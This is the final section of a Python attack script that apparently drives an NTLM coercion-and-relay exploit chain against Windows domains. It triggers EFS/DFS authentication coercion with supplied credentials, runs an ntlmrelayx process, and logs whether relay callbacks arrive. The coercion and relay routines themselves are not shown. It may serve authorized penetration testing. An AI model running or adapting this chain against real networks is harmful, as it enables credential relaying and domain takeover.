                relay_monitor.selftest_passed = True
                relay_monitor.stage = relay_monitor.STAGE_LISTENING
                log("INFO", "..", "Monitor reset — everything from here on is the REAL coercion.", C.DIM)
            else:
                relay_monitor.selftest_failed = True
                log("FAIL", "!!", f"{C.BG_RED}{C.WHITE} Self-test callback did not arrive {C.RST}", C.RED)
                log("FAIL", "..", "This points at coercion/transport (EFS/DFS service, creds, firewall) rather", C.RED)
                log("FAIL", "..", "than the DNS record.  NOTE: this method may just not call back to a plain IP —", C.YELLOW)
                log("FAIL", "..", "continuing to the real coercion anyway; its result is the verdict that counts.", C.YELLOW)
                log_result("Coercion self-test (plain listener)", False, "no callback")

        run_coercion(args.coerce_target, domain, user, args.password, args.method)

        log("RELAY", "..", "Waiting 15s for relay output to settle...")
        time.sleep(15)
        print_summary(relay_monitor)

        print(f"{C.BOLD}[*] Exploit chain triggered. Watching for relay activity...{C.RST}")
        print(f"{C.DIM}    Press Ctrl+C to stop.{C.RST}")
        if pcap:
            print(f"{C.DIM}    Packet capture: {pcap.outfile}{C.RST}")

        ntlmrelay_proc.wait()

    except KeyboardInterrupt:
        print(f"\n{C.YELLOW}[*] Stopping...{C.RST}")
        print_summary(relay_monitor)
        # On Windows, offer to restart LanmanServer
        if IS_WINDOWS:
            print(f"\n{C.YELLOW}[*] Remember to restart the Windows SMB service:{C.RST}")
            print(f"    {C.CYAN}net start LanmanServer{C.RST}\n")

    finally:
        # Always clean up child processes and background threads, whatever
        # happened above (Ctrl+C, sys.exit, or an unexpected exception).
        if ntlmrelay_proc and ntlmrelay_proc.poll() is None:
            ntlmrelay_proc.terminate()
        if relay_monitor:
            relay_monitor.stop()
        if conn_monitor:
            conn_monitor.stop()
        if pcap and pcap.proc:
            pcap.stop()


if __name__ == "__main__":
    main()
